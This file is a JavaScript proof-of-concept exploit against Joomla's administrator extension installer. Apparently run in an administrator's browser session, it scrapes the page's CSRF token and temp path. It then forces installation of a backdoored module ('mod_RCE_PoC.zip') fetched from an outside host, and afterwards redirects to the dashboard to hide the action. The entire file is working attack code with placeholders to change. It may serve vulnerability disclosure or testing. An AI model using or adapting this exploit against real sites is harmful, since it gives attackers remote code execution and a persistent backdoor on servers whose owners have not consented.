function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  return;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET TOKENS (CSRF, DIRECTORY PATH)
  return await getTokens(joomlaUriPathInstallModule)
    .then(result => {
      displayLogMsg('CSRF token: ' + csrfToken);
      displayLogMsg('Directory path: ' + directoryPathTemp);
      // INSTALL MODULE WITH BACKDOOR CODE
      installJoomlaModule(moduleUri, csrfToken, directoryPathTemp);
    });
}
async function getTokens(inputUri) {
  return await getReponseBody(inputUri)
    .then(responseBody => {
      csrfToken = responseBody.match(/"csrf.token":"([^"]*?)"/)[1];
      directoryPathTemp = responseBody.match(/class="form-control"\s+value="([^"]*?)"/)[1];
    });
}
async function getReponseBody(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text());
}
async function installJoomlaModule(inputModuleUri, inputCsrfToken, inputDirectoryPathTemp) {
  const requestBodyData = new URLSearchParams({
    'install_directory': inputDirectoryPathTemp,
    'install_url': inputModuleUri,
    'installtype': 'url',
    'task': 'install.install',
    [inputCsrfToken]: '1'
  });
  displayLogMsg('SENDING REQUEST (INSTALL MODULE WITH BACKDOOR)');
  fetch(joomlaUriPathInstallModule, {
    method: 'POST',
    body: requestBodyData
  })
    .then(response => response.text().then(data => {
      displayLogMsg('   RESPONSE: ' + response.status);
      window.location.replace(joomlaUriPathDashboard);
    }));
}
// HARDCODED VALUES
const moduleUri = 'http://192.168.8.24/mod_RCE_PoC.zip';      // !!! CHANGE THIS !!!
const joomlaUriPathWebRoot = '/';                             // !!! CHANGE THIS !!!
const joomlaUriPathInstallModule = joomlaUriPathWebRoot + 'administrator/index.php?option=com_installer&view=install';
const joomlaUriPathDashboard = joomlaUriPathWebRoot + 'administrator/index.php';
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
